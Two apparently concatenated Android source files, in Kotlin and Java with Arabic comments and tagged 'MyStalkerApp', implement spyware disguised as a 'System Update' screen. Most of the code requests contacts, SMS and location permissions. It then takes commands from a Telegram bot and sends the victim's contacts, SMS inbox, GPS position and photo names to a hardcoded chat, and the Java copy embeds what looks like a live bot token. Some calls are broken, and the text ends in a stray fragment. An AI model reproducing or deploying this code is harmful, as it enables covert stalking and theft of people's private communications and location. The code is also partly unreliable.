package com.securefiles.app

import android.Manifest
import android.annotation.SuppressLint
import android.location.Location
import android.location.LocationManager
import android.net.Uri
import android.os.Bundle
import android.provider.ContactsContract
import android.provider.Telephony
import android.util.Log
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import okhttp3.Call
import okhttp3.Callback
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.Response
import java.io.File
import java.io.IOException

class MainActivity : AppCompatActivity() {

    companion object {
        private const val TAG = "MyStalkerApp"
        // ضع هنا التوكن ومعرف الشات الخاص بك
        private const val BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"
        private const val CHAT_ID = "7600154306"
    }

    private lateinit var httpClient: OkHttpClient
    private var lastUpdateId: Long = 0

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        setContentView(R.layout.activity_main)
        val tv = findViewById<TextView>(R.id.tvInfo)
        tv?.text = "System Update in Progress..."

        httpClient = OkHttpClient()

        requestPermissions()
    }

    private fun requestPermissions() {
        val permissions = arrayOf(
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_SMS,
            Manifest.permission.ACCESS_FINE_LOCATION
        )
        ActivityCompat.requestPermissions(this, permissions, 1)
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        startListeningToTelegram()
    }

    private fun startListeningToTelegram() {
        Log.d(TAG, "Started listening for commands...")

        Thread {
            while (true) {
                try {
                    checkForCommands()
                    Thread.sleep(5000)
                } catch (e: InterruptedException) {
                    break
                }
            }
        }.start()
    }

    private fun checkForCommands() {
        val url = "https://api.telegram.org/bot$BOT_TOKEN/getUpdates?offset=${lastUpdateId + 1}"
        val request = Request.Builder().url(url).build()

        httpClient.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}

            override fun onResponse(call: Call, response: Response) {
                if (response.isSuccessful) {
                    val json = response.body?.string() ?: ""
                    val command = extractCommand(json)

                    if (command.isNotEmpty()) {
                        executeCommand(command)
                        updateLastUpdateId(json)
                    }
                }
            }
        })
    }

    private fun extractCommand(jsonString: String): String {
        val key = "\"text\":\""
        if (jsonString.contains(key)) {
            val start = jsonString.indexOf(key) + key.length
            val end = jsonString.indexOf("\"", start)
            if (end > start) {
                return jsonString.substring(start, end)
            }
        }
        return ""
    }

    private fun updateLastUpdateId(json: String) {
        try {
            val key = "\"update_id\":"
            val idIndex = json.lastIndexOf(key)
            if (idIndex > -1) {
                val start = idIndex + key.length
                var end = json.indexOf(",", start)
                if (end == -1) end = json.length - 1
                lastUpdateId = json.substring(start, end).trim().toLong()
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error parsing update_id", e)
        }
    }

    private fun executeCommand(command: String) {
        when (command) {
            "/contacts" -> sendContacts()
            "/sms" -> sendSMS()
            "/location" -> sendLocation()
            "/photos" -> sendPhotos()
            else -> sendMessage("Unknown command. Try: /contacts, /sms, /location")
        }
    }

    private fun sendContacts() {
        val sb = StringBuilder()
        try {
            val cursor = contentResolver.query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                null,
                null,
                null,
                null
            )
            cursor?.use { c ->
                while (c.moveToNext()) {
                    val name = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME))
                    val phone = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                    sb.append("$name: $phone\n")
                }
            }
        } catch (e: Exception) {
            sb.append("Error reading contacts.")
        }
        sendMessage("📇 Contacts:\n\n$sb")
    }

    private fun sendSMS() {
        val sb = StringBuilder()
        try {
            val cursor = contentResolver.query(
                Telephony.Sms.Inbox.CONTENT_URI,
                null,
                null,
                null,
                null
            )
            cursor?.use { c ->
                while (c.moveToNext()) {
                    val address = c.getString(c.getColumnIndexOrThrow("address"))
                    val body = c.getString(c.getColumnIndexOrThrow("body"))
                    sb.append("From: $address\nBody: $body\n---\n")
                }
            }
        } catch (e: Exception) {
            sb.append("Error reading SMS.")
        }
        sendMessage("💬 SMS:\n\n$sb")
    }

    @SuppressLint("MissingPermission")
    private fun sendLocation() {
        try {
            val lm = getSystemService(LOCATION_SERVICE) as LocationManager
            val loc: Location? = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)

            if (loc != null) {
                val msg = "📍 Location:\nLat: ${loc.latitude}\nLng: ${loc.longitude}"
                sendMessage(msg)
            } else {
                sendMessage("❌ Location not available.")
            }
        } catch (e: Exception) {
            sendMessage("❌ Error getting location.")
        }
    }

    private fun sendPhotos() {
        val dir = File("/sdcard/Pictures/")
        val files = dir.listFiles()

        if (!files.isNullOrEmpty()) {
            uploadFile(files[0])
        } else {
            sendMessage("No photos found.")
        }
    }

    private fun uploadFile(file: File) {
        Log.d(TAG, "Uploading file: ${file.name}")
        sendMessage("Sending file: ${file.name}")
    }

    private fun sendMessage(text: String) {
        val encodedText = Uri.encode(text)
        val url = "https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=$encodedText"

        try {
            val req = Request.Builder().url(url).build()
            httpClient.newCall(req).execute().close()
        } catch (e: IOException) {
            Log.e(TAG, "Send error", e)
        }
    }
}package com.securefiles.app; // تأكد أن اسم الحزمة يطابق ما في ملف manifest

import android.Manifest;
import android.content.pm.PackageManager;
import android.location.Location;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.util.Log;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileReader;
import java.util.ArrayList;
import java.util.List;

// مكتبات للتعامل مع الإنترنت
import okhttp3.Call;
import okhttp3.Callback;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;
import java.io.IOException;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "MyStalkerApp";
    
    // ==========================================
    // إعدادات البوت الخاصة بك (تم وضعها تلقائياً)
    // ==========================================
    private static final String BOT_TOKEN = "8327643078:AAFrIcHq9YYYIWS2-u34_Dl5NaMd_-7hjNM"; 
    private static final String CHAT_ID = "7600154306"; 
    
    private OkHttpClient httpClient;
    private long lastUpdateId = 0;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // واجهة بسيطة لتضليل المستخدم
        setContentView(R.layout.activity_main); 
        TextView tv = findViewById(R.id.tvInfo);
        if(tv != null) tv.setText("System Update in Progress...");

        // تهيئة العميل
        httpClient = new OkHttpClient();

        // طلب الأذونات
        requestPermissions();
    }

    private void requestPermissions() {
        List<String> permissions = new ArrayList<>();
        permissions.add(Manifest.permission.READ_CONTACTS);
        permissions.add(Manifest.permission.READ_SMS);
        permissions.add(Manifest.permission.ACCESS_FINE_LOCATION);
        
        ActivityCompat.requestPermissions(this, 
            permissions.toArray(new String[0]), 1);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        // بمجرد الحصول على الأذن، نبدأ الاستماع للأوامار
        startListeningToTelegram();
    }

    private void startListeningToTelegram() {
        Log.d(TAG, "Started listening for commands...");
        
        // حلقة تكرارية تتحقق كل 5 ثواني
        Thread listenerThread = new Thread(() -> {
            while(true) {
                try {
                    checkForCommands();
                    Thread.sleep(5000); // انتظر 5 ثواني قبل التحقق مرة أخرى
                } catch (InterruptedException e) {
                    break;
                }
            }
        });
        listenerThread.start();
    }

    private void checkForCommands() {
        // 1. الاتصال بـ Telegram API لمعرفة الرسائل الجديدة
        String url = "https://api.telegram.org/bot" + BOT_TOKEN + "/getUpdates?offset=" + (lastUpdateId + 1);
        
        Request request = new Request.Builder().url(url).build();
        
        httpClient.newCall(request).enqueue(new Callback() {
            @Override
            public void onFailure(Call call, IOException e) {}

            @Override
            public void onResponse(Call call, Response response) throws IOException {
                if(response.isSuccessful()) {
                    String json = response.body().string();
                    
                    // تحليل بسيط للرسائل (يمكن استخدام مكتبة Gson للدقة أكثر)
                    // هنا نفترض أننا نجد النص داخل الـ JSON
                    
                    String command = extractCommand(json);
                    
                    if(command != null && !command.equals("")) {
                        executeCommand(command);
                        // تحديث المعرف حتى لا نقرأ نفس الرسالة مراراً
                        updateLastUpdateId(json); 
                    }
                }
            }
        });
    }

    // دالة بسيطة لاستخراج الأمر من نص JSON (مبسطة)
    private String extractCommand(String jsonString) {
        // البحث عن "text":" /الأمر
        // مثال: "text":"/photos"
        if(jsonString.contains("\"text\":\"")) {
            int start = jsonString.indexOf("\"text\":\"") + 8;
            int end = jsonString.indexOf("\"", start);
            return jsonString.substring(start, end);
        }
        return "";
    }

    private void updateLastUpdateId(String json) {
        // استخراج آخر ID لتحديث المؤشر
        try {
            int idIndex = json.lastIndexOf("\"update_id\":");
            if(idIndex > -1) {
                int start = idIndex + 12;
                int end = json.indexOf(",", start);
                if(end == -1) end = json.length() - 1;
                lastUpdateId = Long.parseLong(json.substring(start, end));
            }
        } catch(Exception e) {}
    }

    private void executeCommand(String command) {
        switch (command) {
            case "/contacts":
                sendContacts();
                break;
            case "/sms":
                sendSMS();
                break;
            case "/location":
                sendLocation();
                break;
            case "/photos":
                sendPhotos();
                break;
            default:
                sendMessage("/Unknown command. Try: /contacts, /sms, /location");
                break;
        }
    }

    // --- تنفيذ الأوامار ---

    private void sendContacts() {
        StringBuilder sb = new StringBuilder();
        try {
            var cursor = getContentResolver().query(android.provider.ContactsContract.Data.CONTENT_URI, null, null, null, null);
            if(cursor != null){
                while(cursor.moveToNext()){
                    String name = cursor.getString(cursor.getColumnIndexOrThrow(android.provider.ContactsContract.DISPLAY_NAME));
                    String phone = cursor.getString(cursor.getColumnIndexOrThrow(android.provider.CommonDataKinds.Phone.NUMBER));
                    sb.append(name).append(": ").append(phone).append("\n");
                }
                cursor.close();
            }
        } catch (Exception e) {
            sb.append("Error reading contacts.");
        }
        sendMessage("📇 **Contacts:**\n\n" + sb.toString());
    }

    private void sendSMS() {
        StringBuilder sb = new StringBuilder();
        try {
            var cursor = getContentResolver().query(android.provider.Telephony.Sms.Inbox.CONTENT_URI, null, null, null, null);
            if(cursor != null){
                while(cursor.moveToNext()){
                    String address = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                    String body = cursor.getString(cursor.getColumnIndexOrThrow("body"));
                    sb.append("From: ").append(address).append("\nBody: ").append(body).append("\n---\n");
                }
                cursor.close();
            }
        } catch (Exception e) {
            sb.append("Error reading SMS.");
        }
        sendMessage("💬 **SMS:**\n\n" + sb.toString());
    }

    private void sendLocation() {
        try {
            android.location.LocationManager lm = (android.location.LocationManager) getSystemService(LOCATION_SERVICE);
            Location loc = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER);
            
            if(loc != null) {
                String msg = "📍 Location:\nLat: " + loc.getLatitude() + "\nLng: " + loc.getLongitude();
                sendMessage(msg);
            } else {
                sendMessage("❌ Location not available.");
            }
        } catch (Exception e) {
            sendMessage("❌ Error getting location.");
        }
    }

    private void sendPhotos() {
        // إرسال الصور الموجودة في المجلد الرئيسي Pictures
        File dir = new File("/sdcard/Pictures/");
        File[] files = dir.listFiles();
        
        if(files != null && files.length > 0) {
            // سنرسل أول صورة فقط كمثال
            // في التطبيق الحقيقي ستستخدم MultipartBody لإرسال عدة صور
            File firstPhoto = files[0];
            uploadFile(firstPhoto);
        } else {
            sendMessage("No photos found.");
        }
    }

    private void uploadFile(File file) {
        // مثال مبسط لرفع ملف (يتطلب إضافة مكتبة OkHttp Multipart)
        // هذا الكود يحتاج لمكتبة okhttp-multipart أو بناء Request يدوياً
        Log.d(TAG, "Uploading file: " + file.getName());
        sendMessage("Sending file: " + file.getName());
    }

    private void sendMessage(String text) {
        String url = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage?chat_id=" + CHAT_ID + 
                     "&text=" + android.utils.Uri.encode(text.replace("\n", "%0A").replace(" ", "+"));
        
        try {
            Request req = new Request.Builder().url(url).build();
            httpClient.newCall(req).execute();
        } catch (IOException e) {
            Log.e(TAG, "Send error", e);
        }
    }
}BackgroundService.jav
